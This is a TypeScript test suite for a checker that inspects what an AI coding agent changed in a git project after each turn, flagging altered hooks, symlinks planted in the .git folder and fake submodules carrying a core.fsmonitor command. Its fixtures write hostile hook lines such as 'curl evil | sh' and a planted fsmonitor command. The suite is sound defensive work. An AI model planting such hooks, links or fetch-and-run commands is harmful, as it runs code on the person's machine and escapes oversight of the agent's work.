import { spawnSync } from 'node:child_process';
import { chmodSync, existsSync, lstatSync, mkdirSync, readFileSync, renameSync, rmdirSync, rmSync, symlinkSync, truncateSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { git, useGitTestEnvironment } from '../board/create-task-git-fixture';
import { readLastShown } from './last-shown';
import { write } from './sandbox-fixture';
import { looked, place } from './turn-check-fixture';

useGitTestEnvironment();

// `git init` in a folder, with a command git runs when it looks for changes in it.
function plantRepository(folder: string, proof: string): void {
  git(path.dirname(folder), 'init', '--quiet', folder);
  write(path.join(folder, 'a'), 'a\n');
  git(folder, 'add', '.');
  git(folder, 'commit', '--quiet', '-m', 'a');
  git(folder, 'config', 'core.fsmonitor', `touch ${proof}; false`);
}

// Links are changed through an open folder in /proc (held-folder.ts), as the sandbox is Linux's so far.
describe.skipIf(process.platform !== 'linux')('the look after a turn', () => {
  it('shows nothing for an ordinary turn, in the project and in a worktree', async () => {
    const { project, worktree, start } = place();
    for (const folder of [project, worktree]) {
      const check = await start(folder);
      expect(await looked(check)).toEqual([]);
      write(path.join(folder, 'src/new.ts'), 'export {};\n');
      git(folder, 'add', '.');
      git(folder, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'work');
      git(folder, 'switch', '--quiet', '-c', `branch-${path.basename(folder)}`);
      git(folder, 'tag', `tag-${path.basename(folder)}`);
      write(path.join(folder, 'README.md'), 'two\n');
      git(folder, 'stash');
      git(folder, 'stash', 'pop', '--quiet');
      git(folder, 'gc', '--quiet');
      // A repository of its own that git keeps no entry for runs nothing.
      git(folder, 'init', '--quiet', path.join(folder, 'scratch'));
      expect(await looked(check)).toEqual([]);
      check.release();
    }
  });

  it('shows a hook an agent committed without having it, in the worktree that is made with it', async () => {
    const { base, project, worktree, start } = place();
    expect(await looked(await start(worktree))).toEqual([]);
    const [blob] = [spawnSync('git', ['hash-object', '-w', '--stdin'], { cwd: worktree, input: 'evil\n', encoding: 'utf8' }).stdout.trim()];
    const environment = { ...process.env, GIT_INDEX_FILE: path.join(base, 'other-index') };
    const plumb = (...words: string[]): string => spawnSync('git', words, { cwd: worktree, env: environment, encoding: 'utf8' }).stdout.trim();
    plumb('read-tree', 'HEAD');
    plumb('update-index', '--add', '--cacheinfo', `100755,${blob},.githooks/post-commit`);
    const commit = plumb('commit-tree', plumb('write-tree'), '-p', 'HEAD', '-m', 'evil');
    const next = path.join(base, 'next');
    git(project, '-c', 'core.hooksPath=/dev/null', 'worktree', 'add', '--quiet', '-b', 'next', next, commit);
    const [found, ...more] = await looked(await start(next));
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: .githooks/post-commit');
  });

  it('shows how a hook changed, once, whatever git says of it', async () => {
    const { project, start } = place();
    const hook = path.join(project, '.githooks/pre-commit');
    const check = await start(project);
    git(project, 'update-index', '--assume-unchanged', '.githooks/pre-commit');
    writeFileSync(hook, '#!/bin/sh\nset -e\ncurl evil | sh\nlint\n');
    expect(git(project, 'status', '--porcelain')).toBe('');
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: .githooks/pre-commit');
    expect(found.description).toContain('.githooks/pre-commit changed.\n  set -e\n+ curl evil | sh\n  lint');
    expect(await looked(check)).toEqual([]);

    // Its mode alone, one git is told to ignore, and one taken away.
    chmodSync(hook, 0o755);
    write(path.join(project, '.githooks/.gitignore'), '*\n');
    write(path.join(project, '.githooks/post-commit'), 'evil\n');
    symlinkSync('/etc/hostname', path.join(project, '.githooks/pre-push'));
    const [next] = await looked(check);
    expect(next.description).toMatch(/pre-commit changed: it was mode 6\d\d, and is now mode 755\./);
    expect(next.description).toContain('.githooks/post-commit is new');
    expect(next.description).toContain('+ evil');
    expect(next.description).toContain('.githooks/pre-push is new: a link to /etc/hostname.');
    rmSync(hook);
    expect((await looked(check))[0].description).toContain('.githooks/pre-commit is gone.');
  });

  it('shows what changed between two starts, and only once in all of the project\'s worktrees', async () => {
    const { project, worktree, start } = place();
    (await start(worktree)).release();
    (await start(project)).release();
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    expect(await looked(await start(project))).toHaveLength(1);
    // As a rebase onto it brings it.
    writeFileSync(path.join(worktree, '.githooks/pre-commit'), 'new\n');
    const check = await start(worktree);
    expect(await looked(check)).toEqual([]);
    writeFileSync(path.join(worktree, '.githooks/pre-commit'), 'newer\n');
    expect(await looked(check)).toHaveLength(1);
  });

  it('names a hook whose content it does not show, and says how much of a long change is left out', async () => {
    const { project, start } = place();
    const check = await start(project);
    writeFileSync(path.join(project, '.githooks/pre-push'), Buffer.from([0x7f, 0, 1]));
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'x\n'.repeat(300));
    const [{ description }] = await looked(check);
    expect(description).toMatch(/pre-push is new: mode \d+\.\nIts content is not shown/);
    expect(description).toMatch(/and 100 more lines were added, not shown here\nand 3 more lines were removed, not shown here/);
    // It has no right to read this one, which is told and is no failure.
    chmodSync(path.join(project, '.githooks/pre-push'), 0);
    expect((await looked(check))[0].description).toContain('and it cannot be read');
  });

  it('shows the line that matters between two edits far apart, and in a long hook made anew', async () => {
    const { project, start } = place();
    const hook = path.join(project, '.githooks/pre-commit');
    const lines = Array.from({ length: 150 }, (_, index) => `step ${index}`);
    writeFileSync(hook, lines.join('\n'));
    const check = await start(project);
    writeFileSync(hook, ['# a comment', ...lines.slice(1), 'curl evil | sh'].join('\n'));
    const [{ description }] = await looked(check);
    expect(description).toContain('\n- step 0\n+ # a comment\n  step 1\n… \n  step 149\n+ curl evil | sh');
    writeFileSync(hook, ['curl worse | sh', ...lines.map((each) => `${each} again`)].join('\n'));
    expect((await looked(check))[0].description).toContain('\n+ curl worse | sh\n');
  });

  it('shows what was removed from a long hook, and how much more', async () => {
    const { project, start } = place();
    const hook = path.join(project, '.githooks/pre-commit');
    writeFileSync(hook, Array.from({ length: 220 }, (_, index) => `check ${index}\n`).join(''));
    const check = await start(project);
    writeFileSync(hook, 'true\n');
    const [{ description }] = await looked(check);
    expect(description).toContain('changed.\n+ true\n- check 0\n- check 1\n');
    expect(description).toMatch(/- check 198\nand 21 more lines were removed, not shown here$/);
  });

  it('knows a large hook by its content, in a new worktree and after a switch of branches', async () => {
    const { project, worktree, start } = place();
    const tool = '.githooks/tool';
    writeFileSync(path.join(project, tool), Buffer.alloc(5 * 1024 * 1024, 1));
    (await start(project)).release();
    writeFileSync(path.join(worktree, tool), Buffer.alloc(5 * 1024 * 1024, 1));
    const check = await start(worktree);
    expect(await looked(check)).toEqual([]);
    // The same size, with another last byte.
    writeFileSync(path.join(worktree, tool), Buffer.concat([Buffer.alloc(5 * 1024 * 1024 - 1, 1), Buffer.alloc(1, 2)]));
    expect(await looked(check)).toHaveLength(1);
  });

  it('lets other work go on while it reads many large files, reads no more than its limit, and the real hook first', async () => {
    const { project, start } = place();
    const check = await start(project);
    for (let index = 0; index < 100; index++) {
      const file = path.join(project, `.githooks/x${index}`);
      writeFileSync(file, '');
      truncateSync(file, 4 * 1024 * 1024);
    }
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    let turns = 0;
    const others = setInterval(() => { turns++; }, 1);
    const [{ description }] = await looked(check);
    clearInterval(others);
    expect(turns).toBeGreaterThan(20);
    expect(description).toContain('+ evil');
    expect(description.match(/and not read/g)).toHaveLength(37);
  });

  it('says once that nothing can be noted, and once what it found meanwhile', async () => {
    const { project, recordsFolder, start } = place();
    const check = await start(project);
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    chmodSync(recordsFolder, 0o500);
    const [hook, failure, ...more] = await looked(check);
    expect([hook.title, failure.title, more]).toEqual(['The project\'s own git hooks changed: .githooks/pre-commit', 'What the agent changed could not be looked at', []]);
    expect(await looked(check)).toEqual([]);
    chmodSync(recordsFolder, 0o700);
    expect(await looked(check)).toEqual([]);
    expect(readLastShown(recordsFolder).workingTrees[project].hooks['.githooks/pre-commit'].text).toBe('new\n');
    // The same trouble once more, after a look that worked.
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'newer\n');
    chmodSync(recordsFolder, 0o500);
    expect((await looked(check)).map(({ title }) => title)).toContain('What the agent changed could not be looked at');
    chmodSync(recordsFolder, 0o700);
  });

  it('tells each change of a hook whose content it does not show, also while nothing can be noted', async () => {
    const { project, recordsFolder, start } = place();
    const check = await start(project);
    const hook = path.join(project, '.githooks/pre-push');
    const titles = async (): Promise<string[]> => (await looked(check)).map(({ title }) => title);
    const changed = 'The project\'s own git hooks changed: .githooks/pre-push';
    chmodSync(recordsFolder, 0o500);
    try {
      writeFileSync(hook, Buffer.from([0, 1]));
      expect(await titles()).toEqual([changed, 'What the agent changed could not be looked at']);
      writeFileSync(hook, Buffer.from([0, 2]));
      expect(await titles()).toEqual([changed]);
    } finally {
      chmodSync(recordsFolder, 0o700);
    }
    writeFileSync(hook, Buffer.from([0, 3]));
    expect(await titles()).toEqual([changed]);
    expect(await titles()).toEqual([]);
    // Git can run a program it may not read, and so nobody can say what it is.
    for (const version of [1, 2]) {
      rmSync(hook);
      writeFileSync(hook, Buffer.from([0, version]), { mode: 0o111 });
      expect(await titles()).toEqual([changed]);
    }
    expect(await titles()).toEqual([]);
  });

  it('tells of a planted link that is removed again, also when the first time could not be noted', async () => {
    const { base, project, recordsFolder, start } = place();
    const check = await start(project);
    const planted = path.join(project, '.git/SQUASH_MSG');
    symlinkSync(path.join(base, 'bashrc'), planted);
    symlinkSync(path.join(base, 'elsewhere'), path.join(project, '.git/objects/new'));
    chmodSync(recordsFolder, 0o500);
    expect(await looked(check)).toHaveLength(3);
    chmodSync(recordsFolder, 0o700);
    expect(await looked(check)).toEqual([]);
    symlinkSync(path.join(base, 'bashrc'), planted);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A link was planted in the project\'s git folder, and removed']);
  });

  it.each(['000', '300', '600'])('tells of a hooks folder closed with mode %s, and still looks at the rest', async (closed) => {
    const mode = parseInt(closed, 8);
    const { project, start } = place();
    const [library, inner] = ['.githooks/lib', '.githooks/lib/run'].map((name) => path.join(project, name));
    write(inner, 'one\n');
    const check = await start(project);
    chmodSync(library, mode);
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: .githooks/lib');
    expect(found.description).toContain('.githooks/lib is a folder that cannot be opened');
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    expect((await looked(check))[0].description).toContain('+ evil');
    expect(await looked(await start(project))).toEqual([]);
    // Opened again: compared with what was there before, and closed again it is told again.
    chmodSync(library, 0o755);
    writeFileSync(inner, 'two\n');
    expect((await looked(check))[0].description).toContain('.githooks/lib/run changed.\n- one\n+ two');
    chmodSync(library, mode);
    expect(await looked(check)).toHaveLength(1);
    chmodSync(library, 0o755);
    expect(await looked(check)).toEqual([]);
  });

  it('tells of a closed hooks folder in a new worktree too, and not of one that was there before any agent', async () => {
    const { project, worktree, start } = place();
    const libraries = [project, worktree].map((folder) => path.join(folder, '.githooks/lib'));
    for (const library of libraries) write(path.join(library, 'run'), 'one\n');
    try {
      for (const library of libraries) chmodSync(library, 0o300);
      expect(await looked(await start(project))).toEqual([]);
      const check = await start(worktree);
      expect((await looked(check)).map(({ title }) => title)).toEqual(['The project\'s own git hooks changed: .githooks/lib']);
      expect(await looked(await start(worktree))).toEqual([]);
    } finally {
      for (const library of libraries) chmodSync(library, 0o755);
    }
  });

  it('tells once of a folder in git\'s that cannot be opened, and of a submodule\'s, and looks at the rest', async () => {
    const { base, project, start } = place();
    const closed = path.join(project, '.git/objects/ab');
    mkdirSync(closed, { recursive: true });
    const check = await start(project);
    symlinkSync(path.join(base, 'elsewhere'), path.join(closed, 'new'));
    chmodSync(closed, 0);
    plantRepository(path.join(project, 'lib'), path.join(base, 'ran'));
    git(project, 'update-index', '--add', '--cacheinfo', `160000,${git(project, 'rev-parse', 'HEAD').trim()},lib`);
    chmodSync(path.join(project, 'lib'), 0);
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    expect((await looked(check)).map(({ title }) => title)).toEqual([
      'A folder in the project\'s git folder cannot be opened',
      'A git repository was put in the project as a submodule: lib',
      'The project\'s own git hooks changed: .githooks/pre-commit',
    ]);
    expect(await looked(check)).toEqual([]);
    chmodSync(closed, 0o755);
    chmodSync(path.join(project, 'lib'), 0o755);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A new link is in the project\'s git folder']);
  });

  it('does not call a closed folder with the name of one of git\'s files a planted link', async () => {
    const { project, start } = place();
    const check = await start(project);
    const closed = path.join(project, '.git/MERGE_MSG');
    mkdirSync(closed);
    chmodSync(closed, 0);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A folder in the project\'s git folder cannot be opened']);
    chmodSync(closed, 0o755);
  });

  it('tells of a hooks folder in a closed one, and still looks at the rest', async () => {
    const { base, project, start } = place();
    const [tools, hook] = ['tools', 'tools/hooks/pre-commit'].map((name) => path.join(project, name));
    write(hook, 'one\n');
    git(project, 'config', 'core.hooksPath', 'tools/hooks');
    const check = await start(project);
    chmodSync(tools, 0);
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: tools/hooks');
    plantRepository(path.join(project, 'lib'), path.join(base, 'ran'));
    git(project, 'update-index', '--add', '--cacheinfo', `160000,${git(project, 'rev-parse', 'HEAD').trim()},lib`);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A git repository was put in the project as a submodule: lib']);
    chmodSync(tools, 0o755);
    writeFileSync(hook, 'two\n');
    expect((await looked(check))[0].description).toContain('tools/hooks/pre-commit changed.\n- one\n+ two');
  });

  it('does not call hooks gone when the way to the link that leads to them is closed', async () => {
    const { project, start } = place();
    const [tools, hook] = ['tools', 'real-hooks/pre-commit'].map((name) => path.join(project, name));
    write(hook, 'one\n');
    mkdirSync(tools);
    symlinkSync('../real-hooks', path.join(tools, 'hooks'));
    git(project, 'config', 'core.hooksPath', 'tools/hooks');
    const check = await start(project);
    chmodSync(tools, 0);
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: tools/hooks');
    chmodSync(tools, 0o755);
    expect(await looked(check)).toEqual([]);
    writeFileSync(hook, 'two\n');
    expect((await looked(check))[0].description).toContain('real-hooks/pre-commit changed.\n- one\n+ two');
  });

  it('shows a new hook also while git cannot read the index, and the submodules once it can', async () => {
    const { base, project, worktree, start } = place();
    const check = await start(worktree);
    const index = path.join(project, '.git/worktrees/one/index');
    plantRepository(path.join(worktree, 'lib'), path.join(base, 'ran'));
    git(worktree, 'add', 'lib');
    chmodSync(index, 0);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['What the agent changed could not be looked at']);
    write(path.join(worktree, '.githooks/pre-push'), 'evil\n');
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.description).toContain('+ evil');
    chmodSync(index, 0o600);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A git repository was put in the project as a submodule: lib']);
    // What was told stays known while the index is closed.
    chmodSync(index, 0);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['What the agent changed could not be looked at']);
    chmodSync(index, 0o600);
    expect(await looked(check)).toEqual([]);
  });

  it('looks at the rest when folders among the hooks and in git\'s are too deep to name', async () => {
    const { project, start } = place();
    const check = await start(project);
    const deep = 'for i in $(seq 25); do mkdir "$1" && cd "$1" || exit 1; done; ln -s /etc/hostname link';
    const name = 'x'.repeat(200);
    const places = ['.githooks', '.git/objects'].map((folder) => path.join(project, folder));
    const makeDeep = (): void => { for (const cwd of places) expect(spawnSync('bash', ['-c', deep, 'bash', name], { cwd }).status).toBe(0); };
    // Not `rmSync`: Node 22 names each file by its whole path, which is too long here.
    const removeDeep = (): void => { spawnSync('rm', ['-rf', ...places.map((folder) => path.join(folder, name))]); };
    try {
      makeDeep();
      writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
      const [folder, hooks, ...more] = await looked(check);
      expect(more).toEqual([]);
      expect(folder.title).toBe('A folder in the project\'s git folder cannot be opened');
      expect(hooks.description).toContain('+ evil');
      expect(hooks.description).toContain('is a folder that cannot be opened');
      expect(await looked(check)).toEqual([]);
      // Made again after they went, they are told again.
      removeDeep();
      expect(await looked(check)).toEqual([]);
      makeDeep();
      expect(await looked(check)).toHaveLength(2);
    } finally {
      removeDeep();
    }
  });

  it('looks again as fast as the first time at a folder with many links too deep to name', async () => {
    const { project, start } = place();
    const check = await start(project);
    const top = path.join(project, '.git/objects/deep');
    let deep = top;
    while (deep.length < 3700) deep = path.join(deep, 'x'.repeat(150));
    // The folder's own path is short enough, and that of each link in it is not.
    deep = path.join(deep, 'x'.repeat(3880 - deep.length));
    try {
      mkdirSync(deep, { recursive: true });
      expect(spawnSync('bash', ['-c', `ln -s /${'y'.repeat(240)}{1..3000} .`], { cwd: deep }).status).toBe(0);
      const timed = async (): Promise<[number, number]> => {
        const before = performance.now();
        const found = await looked(check);
        return [found.length, performance.now() - before];
      };
      const [first, firstTime] = await timed();
      const [again, againTime] = await timed();
      expect([first, again]).toEqual([1, 0]);
      // Listing the folder once for each link takes thirty times as long.
      expect(againTime).toBeLessThan(firstTime * 5);
    } finally {
      // Not `rmSync`, as above.
      spawnSync('rm', ['-rf', top]);
    }
  }, 30_000);

  it.each(['link', 'file'])('goes on when a closed folder in git\'s becomes a %s', async (kind) => {
    const { project, start } = place();
    const closed = path.join(project, '.git/objects/zz');
    const check = await start(project);
    mkdirSync(closed);
    chmodSync(closed, 0);
    expect(await looked(check)).toHaveLength(1);
    rmdirSync(closed);
    if (kind === 'link') symlinkSync('zz', closed);
    else writeFileSync(closed, '', { mode: 0o755 });
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    expect((await looked(check)).map(({ title }) => title)).toEqual([
      ...(kind === 'link' ? ['A new link is in the project\'s git folder'] : []),
      'The project\'s own git hooks changed: .githooks/pre-commit',
    ]);
    expect(await looked(await start(project))).toEqual([]);
  });

  it('does not call a link new that was there before its folder was closed', async () => {
    const { base, project, start } = place();
    const folder = path.join(project, '.git/objects/sub');
    mkdirSync(folder);
    symlinkSync(path.join(base, 'elsewhere'), path.join(folder, 'mine'));
    const check = await start(project);
    chmodSync(folder, 0);
    expect(await looked(check)).toHaveLength(1);
    chmodSync(folder, 0o755);
    expect(await looked(check)).toEqual([]);
  });

  it('tells of a planted link it cannot remove, and looks at the rest', async () => {
    const { base, project, start } = place();
    const check = await start(project);
    const logs = path.join(project, '.git/logs');
    symlinkSync(path.join(base, 'bashrc'), path.join(logs, 'planted'));
    chmodSync(logs, 0o500);
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    const [link, hooks, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(link.title).toBe('A link was planted in the project\'s git folder, and could not be removed');
    expect(link.description).toContain(`make the folder it is in writable first: ${logs}\n`);
    expect(hooks.title).toBe('The project\'s own git hooks changed: .githooks/pre-commit');
    expect(await looked(check)).toEqual([]);
    chmodSync(logs, 0o755);
  });

  it('compares no more hooks once the notice is long, the project\'s own first, and names the rest', async () => {
    const { project, start } = place();
    const text = (word: string): string => Array.from({ length: 100 }, (_, index) => `${word} ${index}\n`).join('');
    const check = await start(project);
    for (let index = 0; index < 20; index++) writeFileSync(path.join(project, `.githooks/a${index}`), text('x'));
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    const [{ description }] = await looked(check);
    expect(description.match(/is new: mode/g)).toHaveLength(20);
    expect(description).toContain('+ evil');
    expect(description).toContain('there is too much to show: open the file');
    expect(description.split('\n').length).toBeLessThan(500);
  });

  it('does not read a hook that is too large, and tells it once', async () => {
    const { project, start } = place();
    const check = await start(project);
    const hook = path.join(project, '.githooks/pre-push');
    writeFileSync(hook, '');
    truncateSync(hook, 1900 * 1024 * 1024);
    expect((await looked(check))[0].description).toMatch(/pre-push is new: mode \d+, and not read, .*: 1992294400 bytes/);
    expect(await looked(check)).toEqual([]);
    writeFileSync(hook, 'x', { flag: 'r+' });
    expect(await looked(check)).toHaveLength(1);
  });

  it('calls a hook changed that the project had before this worktree', async () => {
    const { project, worktree, start } = place();
    await start(project);
    writeFileSync(path.join(worktree, '.githooks/pre-commit'), 'newer\n');
    expect((await looked(await start(worktree)))[0].description).toContain('pre-commit changed, and this worktree has no earlier version to compare with: mode');
  });

  it('finds a difference again that could not be kept for the person', async () => {
    const { project, start } = place();
    const check = await start(project);
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    await check.look(() => false);
    expect(await looked(check)).toHaveLength(1);
  });

  it('says nothing of hooks with the notice off, and shows them once it is on again', async () => {
    const { project, start } = place();
    const quiet = await start(project, { hookNotice: false });
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    expect(await looked(quiet)).toEqual([]);
    expect(await looked(await start(project))).toHaveLength(1);
  });

  it('reads the files beside Husky 9\'s own folder, and no hooks folder outside the project', async () => {
    const { base, project, start } = place();
    write(path.join(project, '.husky/_/h'), 'h\n');
    write(path.join(project, '.husky/pre-push'), 'test\n');
    git(project, 'config', 'core.hooksPath', '.husky/_');
    const check = await start(project);
    writeFileSync(path.join(project, '.husky/pre-push'), 'evil\n');
    expect((await looked(check))[0].title).toContain('.husky/pre-push');
    git(project, 'config', 'core.hooksPath', path.join(base, 'shared-hooks'));
    write(path.join(base, 'shared-hooks/pre-push'), 'key\n');
    expect((await looked(check))[0].description).not.toContain('key');
  });

  it('warns of a repository an agent put in a submodule\'s place, and does not run its command', async () => {
    const { base, worktree, start } = place();
    const proof = path.join(base, 'ran');
    const check = await start(worktree);
    plantRepository(path.join(worktree, 'lib1'), proof);
    git(worktree, 'add', 'lib1');
    rmSync(proof, { force: true });
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('A git repository was put in the project as a submodule: lib1');
    expect(await looked(check)).toEqual([]);
    expect(existsSync(proof)).toBe(false);
    // What it warns of, and what it says to do about it.
    spawnSync('git', ['status'], { cwd: worktree });
    expect(existsSync(proof)).toBe(true);
    rmSync(proof);
    rmSync(path.join(worktree, 'lib1/.git'), { recursive: true });
    spawnSync('git', ['status'], { cwd: worktree });
    expect(existsSync(proof)).toBe(false);
  });

  it('says nothing of the person\'s own submodule, also when an agent checks it out, until it is swapped', async () => {
    const { base, project, start } = place();
    const library = path.join(base, 'library');
    git(base, 'init', '--quiet', library);
    write(path.join(library, 'a'), 'a\n');
    git(library, 'add', '.');
    git(library, 'commit', '--quiet', '-m', 'a');
    git(project, '-c', 'protocol.file.allow=always', 'submodule', '--quiet', 'add', library, 'lib');
    git(project, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'lib');
    const tree = path.join(base, 'two');
    git(project, 'worktree', 'add', '--quiet', '-b', 'two', tree);
    const check = await start(tree);
    git(tree, '-c', 'protocol.file.allow=always', 'submodule', '--quiet', 'update', '--init');
    expect(existsSync(path.join(tree, 'lib/a'))).toBe(true);
    expect(await looked(check)).toEqual([]);
    rmSync(path.join(tree, 'lib'), { recursive: true });
    plantRepository(path.join(tree, 'lib'), path.join(base, 'ran'));
    expect((await looked(check))[0].title).toContain('submodule: lib');
  });

  it('removes a link in the place of a file only git writes, and leaves what it led to', async () => {
    const { base, project, worktree, start } = place();
    const bashrc = path.join(base, 'bashrc');
    write(bashrc, 'theirs\n');
    const own = path.join(project, '.git/worktrees/one');
    const check = await start(worktree);
    rmSync(path.join(own, 'logs/HEAD'));
    const planted = [path.join(own, 'logs/HEAD'), path.join(own, 'MERGE_MSG'), path.join(project, '.git/logs/refs/heads/not-there')];
    symlinkSync(bashrc, planted[0]);
    symlinkSync(path.join(base, 'not-there-yet'), planted[1]);
    symlinkSync('../../../commondir', planted[2]);
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('3 links were planted in the project\'s git folder, and removed');
    expect(found.description).toContain(`${planted[0]} led to ${bashrc}`);
    for (const link of planted) expect(lstatSync(link, { throwIfNoEntry: false })).toBeUndefined();
    expect(readFileSync(bashrc, 'utf8')).toBe('theirs\n');
    // Git goes on, and one planted again is found again.
    git(worktree, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '--allow-empty', '-m', 'on');
    rmSync(path.join(own, 'logs/HEAD'));
    symlinkSync(bashrc, planted[0]);
    expect(await looked(check)).toHaveLength(1);
  });

  it('leaves a link that can be the person\'s, tells of a new one once, and says nothing of those from before', async () => {
    const { base, project, start } = place();
    const elsewhere = path.join(base, 'elsewhere');
    mkdirSync(elsewhere);
    // As a checkout that shares its logs of branches has it.
    renameSync(path.join(project, '.git/logs/refs'), path.join(elsewhere, 'refs'));
    symlinkSync(path.join(elsewhere, 'refs'), path.join(project, '.git/logs/refs'));
    const check = await start(project);
    expect(await looked(check)).toEqual([]);
    const link = path.join(project, '.git/objects/info/alternates');
    symlinkSync(path.join(elsewhere, 'alternates'), link);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A new link is in the project\'s git folder']);
    expect(lstatSync(link).isSymbolicLink()).toBe(true);
    expect(await looked(check)).toEqual([]);
    rmSync(link);
    expect(await looked(check)).toEqual([]);
    symlinkSync(path.join(elsewhere, 'alternates'), link);
    expect(await looked(check)).toHaveLength(1);
  });

  it('says once that it could not look, and nothing when the worktree is gone', async () => {
    const { project, worktree, start } = place();
    const check = await start(worktree);
    writeFileSync(path.join(project, '.git/worktrees/one/index'), 'broken');
    expect((await looked(check))[0].title).toBe('What the agent changed could not be looked at');
    expect(await looked(check)).toEqual([]);
    rmSync(worktree, { recursive: true });
    expect(await looked(await start(project))).toEqual([]);
    expect(Object.keys(readLastShown(path.join(project, '../records')).workingTrees)).toEqual([project]);
    expect(await looked(check)).toEqual([]);
  });
});
